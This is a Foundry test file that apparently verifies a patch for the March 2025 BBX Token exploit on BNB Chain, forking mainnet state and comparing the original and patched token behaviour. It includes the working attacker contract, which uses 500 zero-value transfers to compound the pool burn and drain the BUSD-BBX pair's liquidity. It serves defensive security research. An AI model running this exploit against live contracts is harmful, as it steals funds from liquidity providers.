// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the BBX Token exploit (BSC, March 2025).
//
// The fix (patch/fix.diff): the daily pool-burn branch of BBXToken._transfer() sets
// `lastBurnTime = block.timestamp` before it burns, so the 3% burn of the pair's BBX
// fires at most once per `lastBurnGapTime` (1 day). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BBXToken.sol) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-03-BBXToken_exp --match-path test/BBXToken_patch.sol -vv

address constant BBX_TOKEN = 0x67Ca347e7B9387af4E81c36cCA4eAF080dcB33E9;
address constant BUSD_TOKEN = 0x55d398326f99059fF775485246999027B3197955;
address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant BBX_PAIR = 0x6051428B580f561B627247119EEd4D0483B8D28e;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

interface IBBXTokenView {
    function lastBurnTime() external view returns (uint256);
    function lastBurnGapTime() external view returns (uint256);
    function burnRate() external view returns (uint256);
}

/// AttackerC from test/BBXToken_exp.sol, unchanged apart from its name.
contract BBXAttacker {
    constructor() payable {
        uint256 balance = address(this).balance;
        address[] memory path = new address[](3);
        path[0] = WBNB_TOKEN;
        path[1] = BUSD_TOKEN;
        path[2] = BBX_TOKEN;
        IPancakeRouter(payable(PANCAKE_ROUTER)).swapExactETHForTokensSupportingFeeOnTransferTokens{value: balance}(
            balance, path, address(this), block.timestamp + 10
        );
    }

    function attack() public {
        for (uint256 i = 0; i < 500; i++) {
            IERC20(BBX_TOKEN).transfer(address(this), 0);
        }

        IERC20(BBX_TOKEN).approve(PANCAKE_ROUTER, type(uint256).max);

        uint256 balanceOfBBX = IERC20(BBX_TOKEN).balanceOf(address(this));

        address[] memory path = new address[](2);
        path[0] = BBX_TOKEN;
        path[1] = BUSD_TOKEN;
        IPancakeRouter(payable(PANCAKE_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            balanceOfBBX, 0, path, msg.sender, block.timestamp + 10
        );
    }

    receive() external payable {}
}

contract BBXTokenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x67ca347e7b9387af4e81c36cca4eaf080dcb33e9.hex";

    address attacker = makeAddr("attacker");

    struct Run {
        uint256 pairBusdBefore; // before the seed buy
        uint256 seedBusd; // BUSD the 0.05 BNB seed put into the pair
        uint256 pairBbxBeforeLoop;
        uint256 pairBbxAfter;
        uint256 pairBusdAfter;
        uint256 profit; // attacker EOA's BUSD, as in the original test
    }

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 47626457 - 1); // same block as the PoC
        vm.label(BBX_TOKEN, "BBX");
        vm.label(BUSD_TOKEN, "BUSD");
        vm.label(BBX_PAIR, "BUSD-BBX pair");
        vm.label(PANCAKE_ROUTER, "PancakeRouter");
        vm.deal(attacker, 1 ether);
    }

    function _applyPatch() internal {
        vm.etch(BBX_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The PoC's exact sequence: deploy (seed buy), roll + warp 15 min, attack().
    function _attack() internal returns (Run memory r) {
        r.pairBusdBefore = IERC20(BUSD_TOKEN).balanceOf(BBX_PAIR);
        // The PoC's plain CREATE address already has code in the fork state (CreateCollision,
        // which also makes the original testExploit fail), so deploy with CREATE2.
        vm.deal(address(this), 0.05 ether);
        BBXAttacker attC = new BBXAttacker{value: 0.05 ether, salt: bytes32(uint256(0xbb8))}();
        r.seedBusd = IERC20(BUSD_TOKEN).balanceOf(BBX_PAIR) - r.pairBusdBefore;

        vm.roll(47626727 - 1);
        vm.warp(block.timestamp + 15 * 60);
        r.pairBbxBeforeLoop = IERC20(BBX_TOKEN).balanceOf(BBX_PAIR);

        vm.prank(attacker);
        attC.attack();

        r.pairBbxAfter = IERC20(BBX_TOKEN).balanceOf(BBX_PAIR);
        r.pairBusdAfter = IERC20(BUSD_TOKEN).balanceOf(BBX_PAIR);
        r.profit = IERC20(BUSD_TOKEN).balanceOf(attacker);
    }

    /// Control: the original BBXToken lets the loop compound the pool burn and the pair is drained.
    function test_vulnerable_exploitDrainsPair() public {
        Run memory r = _attack();
        emit log_named_decimal_uint("vulnerable: seed buy put into the pair (BUSD)", r.seedBusd, 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD", r.profit, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD after", r.pairBusdAfter, 18);
        assertGt(r.profit, 11_000 ether, "vulnerable pair should be drained");
        assertLt(r.pairBusdAfter, r.pairBusdBefore - 9_000 ether, "pair lost its BUSD");
    }

    /// Patched: the same 500 transfers burn the pool once; the sell returns less than the seed cost.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        Run memory r = _attack();
        emit log_named_decimal_uint("patched: seed buy put into the pair (BUSD)", r.seedBusd, 18);
        emit log_named_decimal_uint("patched: attacker BUSD", r.profit, 18);
        emit log_named_decimal_uint("patched: pair BBX before loop", r.pairBbxBeforeLoop, 18);
        emit log_named_decimal_uint("patched: pair BUSD before seed buy", r.pairBusdBefore, 18);
        emit log_named_decimal_uint("patched: pair BUSD after", r.pairBusdAfter, 18);

        assertEq(IBBXTokenView(BBX_TOKEN).lastBurnTime(), block.timestamp, "the burn restarted the clock");
        // The attacker gets back less BUSD than its 0.05 BNB seed put in: a loss.
        assertLt(r.profit, r.seedBusd, "attacker must not profit");
        // The pair ends with more BUSD than before the attack started: no LP money left it.
        assertGt(r.pairBusdAfter, r.pairBusdBefore, "pair BUSD not drained");
        // Only one 3% burn happened during the loop (the sell adds BBX on top).
        assertGt(r.pairBbxAfter, r.pairBbxBeforeLoop * 9700 / 10000, "pool BBX burned only once");
    }

    /// The daily burn still works: exactly one 3% burn per lastBurnGapTime, and buys,
    /// transfers and sells go through.
    function test_patched_dailyBurnOncePerIntervalAndTrading() public {
        _applyPatch();
        IBBXTokenView bbx = IBBXTokenView(BBX_TOKEN);
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);

        // Buy at the fork block (burn gate still closed): taxed buy works.
        address[] memory buyPath = new address[](3);
        buyPath[0] = WBNB_TOKEN;
        buyPath[1] = BUSD_TOKEN;
        buyPath[2] = BBX_TOKEN;
        vm.prank(alice);
        IPancakeRouter(payable(PANCAKE_ROUTER)).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.1 ether}(
            0, buyPath, alice, block.timestamp + 10
        );
        uint256 aliceBbx = IERC20(BBX_TOKEN).balanceOf(alice);
        assertGt(aliceBbx, 0, "alice bought BBX");

        // Open the gate: the first transfer burns 3% of the pool once and restarts the clock.
        vm.warp(bbx.lastBurnTime() + bbx.lastBurnGapTime());
        uint256 pool0 = IERC20(BBX_TOKEN).balanceOf(BBX_PAIR);
        vm.prank(alice);
        IERC20(BBX_TOKEN).transfer(bob, 1 ether);
        uint256 pool1 = IERC20(BBX_TOKEN).balanceOf(BBX_PAIR);
        assertEq(pool1, pool0 - pool0 * bbx.burnRate() / 10000, "one 3% burn");
        assertEq(bbx.lastBurnTime(), block.timestamp, "clock restarted");
        assertEq(IERC20(BBX_TOKEN).balanceOf(bob), 1 ether, "plain transfer untaxed");
        (, uint256 reserveBbx,) = IPancakePair(BBX_PAIR).getReserves();
        assertEq(reserveBbx, pool1, "pair synced to the burned balance");

        // More transfers in the same interval do not burn again.
        for (uint256 i = 0; i < 20; i++) {
            vm.prank(alice);
            IERC20(BBX_TOKEN).transfer(alice, 0);
        }
        assertEq(IERC20(BBX_TOKEN).balanceOf(BBX_PAIR), pool1, "no second burn within the day");

        // One second before the next interval: still no burn; at the interval: one more burn.
        vm.warp(block.timestamp + bbx.lastBurnGapTime() - 1);
        vm.prank(bob);
        IERC20(BBX_TOKEN).transfer(bob, 0);
        assertEq(IERC20(BBX_TOKEN).balanceOf(BBX_PAIR), pool1, "gate still closed");
        vm.warp(block.timestamp + 1);
        vm.prank(bob);
        IERC20(BBX_TOKEN).transfer(bob, 0);
        assertEq(IERC20(BBX_TOKEN).balanceOf(BBX_PAIR), pool1 - pool1 * bbx.burnRate() / 10000, "next day's burn");

        // Selling still works (taxed sell, BUSD out).
        address[] memory sellPath = new address[](2);
        sellPath[0] = BBX_TOKEN;
        sellPath[1] = BUSD_TOKEN;
        uint256 sellAmount = IERC20(BBX_TOKEN).balanceOf(alice);
        vm.startPrank(alice);
        IERC20(BBX_TOKEN).approve(PANCAKE_ROUTER, type(uint256).max);
        IPancakeRouter(payable(PANCAKE_ROUTER)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            sellAmount, 0, sellPath, alice, block.timestamp + 10
        );
        vm.stopPrank();
        assertGt(IERC20(BUSD_TOKEN).balanceOf(alice), 0, "alice sold BBX for BUSD");
        assertEq(IERC20(BBX_TOKEN).balanceOf(alice), 0, "alice sold everything");
        emit log_named_decimal_uint("alice bought BBX", aliceBbx, 18);
        emit log_named_decimal_uint("pool BBX before first daily burn", pool0, 18);
        emit log_named_decimal_uint("pool BBX after first daily burn", pool1, 18);
        emit log_named_decimal_uint("alice BUSD from sell", IERC20(BUSD_TOKEN).balanceOf(alice), 18);
    }
}
